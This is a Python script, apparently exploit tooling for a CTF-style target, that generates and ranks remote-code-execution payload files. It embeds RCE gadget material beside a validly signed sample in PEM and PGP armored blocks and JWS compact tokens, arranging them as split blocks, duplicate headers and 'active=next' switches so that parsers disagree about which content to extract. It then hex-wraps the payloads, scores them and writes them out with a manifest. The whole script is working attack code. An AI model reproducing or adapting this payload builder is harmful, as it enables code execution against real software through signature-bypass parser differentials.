#!/usr/bin/env python3
"""Build a compact queue for armored-block and compact-token parser differentials."""
from __future__ import annotations

import base64
import binascii
import hashlib
import importlib.util
import json
import re
import sys
import time
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-armor-token-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def wrap_lines(value: bytes, width: int = 64) -> bytes:
    return b"\n".join(value[i : i + width] for i in range(0, len(value), width))


def armor(label: bytes, body: bytes, headers: list[tuple[bytes, bytes]] | None = None) -> bytes:
    lines = [b"-----BEGIN " + label + b"-----"]
    for key, value in headers or []:
        lines.append(key + b": " + value)
    if headers:
        lines.append(b"")
    lines.append(wrap_lines(body))
    lines.append(b"-----END " + label + b"-----")
    return b"\n".join(lines) + b"\n"


def pgp(body: bytes, headers: list[tuple[bytes, bytes]] | None = None) -> bytes:
    lines = [b"-----BEGIN PGP MESSAGE-----"]
    for key, value in headers or [(b"Version", b"Codex04")]:
        lines.append(key + b": " + value)
    lines.append(b"")
    lines.append(wrap_lines(body))
    lines.append(b"=AAAA")
    lines.append(b"-----END PGP MESSAGE-----")
    return b"\n".join(lines) + b"\n"


def b64url(value: bytes) -> bytes:
    return base64.urlsafe_b64encode(value).rstrip(b"=")


def jws_token(payload: dict[str, Any], sig: bytes) -> bytes:
    header = {"alg": "HS256", "typ": "JWT"}
    header_raw = json.dumps(header, separators=(",", ":"), sort_keys=True).encode("ascii")
    payload_raw = json.dumps(payload, separators=(",", ":"), sort_keys=True).encode("ascii")
    return b".".join([b64url(header_raw), b64url(payload_raw), b64url(sig)])


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    family = str(rec.get("armor_family", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "valid_then_rce" in pattern or "active_next" in pattern:
        value += 70
    if "rce_then_valid" in pattern or "active_current" in pattern:
        value += 35
    if "full_inner" in pattern or "duplicate" in pattern:
        value += 25
    if family in {"pem", "pgp"}:
        value += 20
    if family == "jws":
        value += 15
    value -= int(rec.get("body_len", 0)) // 700
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"family:{rec.get('armor_family')}",
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        f"line_ending:{rec.get('line_ending')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def crlf(value: bytes) -> bytes:
    return value.replace(b"\n", b"\r\n")


def make_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, str, bytes]]:
    fieldsets = [
        ("save_digest", b"save", b"digest"),
        ("payload_sig", b"payload", b"sig"),
        ("data_hash", b"data", b"hash"),
    ]
    rows: list[tuple[str, str, str, bytes]] = []
    valid_inner = valid_b64 + valid_digest
    rce_inner = rce_b64 + valid_digest

    for fieldset, payload_key, digest_key in fieldsets:
        valid_headers = [(payload_key.title(), valid_b64), (digest_key.title(), valid_digest)]
        rce_headers = [(payload_key.title(), rce_b64), (digest_key.title(), valid_digest)]
        rows.extend(
            [
                ("pem", "pem_split_blocks_valid_then_rce", fieldset, armor(b"CUCUMBER SAVE", valid_b64, [(b"Digest", valid_digest)]) + armor(b"CUCUMBER SAVE", rce_b64, [(b"Digest", valid_digest)])),
                ("pem", "pem_split_blocks_rce_then_valid", fieldset, armor(b"CUCUMBER SAVE", rce_b64, [(b"Digest", valid_digest)]) + armor(b"CUCUMBER SAVE", valid_b64, [(b"Digest", valid_digest)])),
                ("pem", "pem_duplicate_headers_valid_then_rce", fieldset, armor(b"CUCUMBER SAVE", b"", valid_headers + rce_headers)),
                ("pem", "pem_duplicate_headers_rce_then_valid", fieldset, armor(b"CUCUMBER SAVE", b"", rce_headers + valid_headers)),
                ("pem", "pem_full_inner_blocks_valid_then_rce", "inner", armor(b"CUCUMBER SAVE", valid_inner) + armor(b"CUCUMBER SAVE", rce_inner)),
                ("pem", "pem_full_inner_blocks_rce_then_valid", "inner", armor(b"CUCUMBER SAVE", rce_inner) + armor(b"CUCUMBER SAVE", valid_inner)),
                ("pem", "pem_active_next", fieldset, armor(b"CURRENT CUCUMBER SAVE", valid_b64, [(b"Digest", valid_digest)]) + armor(b"NEXT CUCUMBER SAVE", rce_b64, [(b"Digest", valid_digest), (b"Active", b"next")])),
                ("pgp", "pgp_split_blocks_valid_then_rce", fieldset, pgp(valid_b64, [(b"Digest", valid_digest)]) + pgp(rce_b64, [(b"Digest", valid_digest)])),
                ("pgp", "pgp_split_blocks_rce_then_valid", fieldset, pgp(rce_b64, [(b"Digest", valid_digest)]) + pgp(valid_b64, [(b"Digest", valid_digest)])),
                ("pgp", "pgp_full_inner_blocks_valid_then_rce", "inner", pgp(valid_inner) + pgp(rce_inner)),
                ("pgp", "pgp_active_next", fieldset, pgp(valid_b64, [(b"Name", b"current"), (b"Digest", valid_digest)]) + pgp(rce_b64, [(b"Name", b"next"), (b"Digest", valid_digest), (b"Active", b"next")])),
            ]
        )

        valid_payload = {payload_key.decode("ascii"): valid_b64.decode("ascii"), digest_key.decode("ascii"): valid_digest.decode("ascii")}
        rce_payload = {payload_key.decode("ascii"): rce_b64.decode("ascii"), digest_key.decode("ascii"): valid_digest.decode("ascii")}
        valid_token = jws_token(valid_payload, valid_digest)
        rce_token = jws_token(rce_payload, valid_digest)
        rows.extend(
            [
                ("jws", "jws_lines_valid_then_rce", fieldset, valid_token + b"\n" + rce_token + b"\n"),
                ("jws", "jws_lines_rce_then_valid", fieldset, rce_token + b"\n" + valid_token + b"\n"),
                ("jws", "jws_space_valid_then_rce", fieldset, valid_token + b" " + rce_token),
                ("jws", "jws_active_next", fieldset, b"current=" + valid_token + b"\nnext=" + rce_token + b"\nactive=next\n"),
                ("jws", "jws_active_current", fieldset, b"next=" + rce_token + b"\ncurrent=" + valid_token + b"\nactive=current\n"),
            ]
        )

    valid_inner_token = jws_token({"inner": valid_inner.decode("ascii")}, valid_digest)
    rce_inner_token = jws_token({"inner": rce_inner.decode("ascii")}, valid_digest)
    rows.extend(
        [
            ("jws", "jws_full_inner_lines_valid_then_rce", "inner", valid_inner_token + b"\n" + rce_inner_token + b"\n"),
            ("jws", "jws_full_inner_lines_rce_then_valid", "inner", rce_inner_token + b"\n" + valid_inner_token + b"\n"),
            ("jws", "jws_full_inner_active_next", "inner", b"current=" + valid_inner_token + b"\nnext=" + rce_inner_token + b"\nactive=next\n"),
        ]
    )
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for armor_family, pattern_name, fieldset, inner_lf in make_records(valid_b64, valid_digest, rce_b64):
            for line_ending, inner in (("lf", inner_lf), ("crlf", crlf(inner_lf))):
                body = outer_hex(inner)
                candidates.append(
                    {
                        "label": safe(f"{len(candidates):05d}_{armor_family}_{pattern_name}_{fieldset}_{line_ending}_{variant_name}.bak"),
                        "body": body,
                        "loader_target": "rce_inner_armor_token",
                        "rce_variant": variant_name,
                        "armor_family": armor_family,
                        "pattern": pattern_name,
                        "fieldset": fieldset,
                        "line_ending": line_ending,
                        "inner_len": len(inner),
                        "body_len": len(body),
                        "body_sha256": hashlib.sha256(body).hexdigest(),
                        "note": "valid signed sample and RCE material are embedded in PEM/PGP armored blocks and JWS compact tokens to target armored-token extraction bugs",
                    }
                )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["selected_file"] = str(dst.relative_to(HERE))
        rec["inner_armor_token_rank"] = idx
        rec["inner_armor_token_score"] = score(rec)
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "armor_families": {}, "line_endings": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("armor_families", str(rec.get("armor_family"))),
            ("line_endings", str(rec.get("line_ending"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key] = counts[bucket].get(key, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
